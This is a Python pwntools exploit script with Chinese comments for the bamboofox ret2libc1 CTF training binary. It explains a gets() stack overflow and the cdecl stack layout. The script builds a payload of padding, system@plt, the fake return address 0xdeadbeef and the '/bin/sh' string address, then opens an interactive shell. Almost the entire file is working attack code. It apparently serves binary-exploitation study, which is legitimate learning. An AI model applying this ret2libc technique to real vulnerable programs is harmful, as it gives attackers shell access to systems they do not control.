#!/usr/bin/env python3
"""
ret2libc1 — 调用 libc 中的 system() 函数
========================================
程序：bamboofox 提供的 ret2libc1（32 位 i386 ELF）

漏洞：main() 中 gets() 栈溢出。
利用：
  - 程序引用了 system() PLT，且 .rodata 段有 "/bin/sh" 字符串
  - 利用栈溢出构造函数调用：system("/bin/sh")

保护状态（checksec）:
  Arch:    i386-32-little
  RELRO:   Partial RELRO
  Stack:   No canary found
  NX:      NX enabled
  PIE:     No PIE

IA-32 cdecl 调用约定：
  - 参数从右到左压栈
  - caller 负责清理栈
  - 被调用函数从栈上读取参数

模拟正常函数调用 system("/bin/sh") 的栈布局：
  [返回地址被覆盖为 system@plt]
  [system 函数的返回地址（fake）]  ← 通常填 0xdeadbeef 或任意值，因为 system 执行后会 execve
  [参数1: "/bin/sh" 地址]

注意：
  - system@plt 地址可从 PLT 表或通过 elf.plt['system'] 获取
  - "/bin/sh" 字符串地址可用 objdump -s 或 ELF().search(b"/bin/sh") 查找
"""

from pwn import *

BINARY = './binaries/ret2libc1'

def exploit():
    elf = ELF(BINARY)
    p = process(BINARY)

    # system@plt 地址（通过 objdump -d 或 elf.plt['system']）
    system_plt = elf.plt['system']

    # "/bin/sh" 字符串地址（从 .rodata 段查找）
    binsh_addr = next(elf.search(b'/bin/sh\x00'))

    offset = 0x6c + 4

    # cdecl 调用栈布局：
    #   [system@plt] [假返回地址] [参数1]
    payload = flat([
        b'A' * offset,
        system_plt,
        0xdeadbeef,  # fake return address
        binsh_addr
    ])

    log.info(f"system@plt: {hex(system_plt)}")
    log.info(f"'/bin/sh' addr: {hex(binsh_addr)}")
    log.info(f"payload length: {len(payload)}")

    p.recvuntil(b'Can you find it !?')
    p.sendline(payload)
    p.interactive()

if __name__ == '__main__':
    exploit()
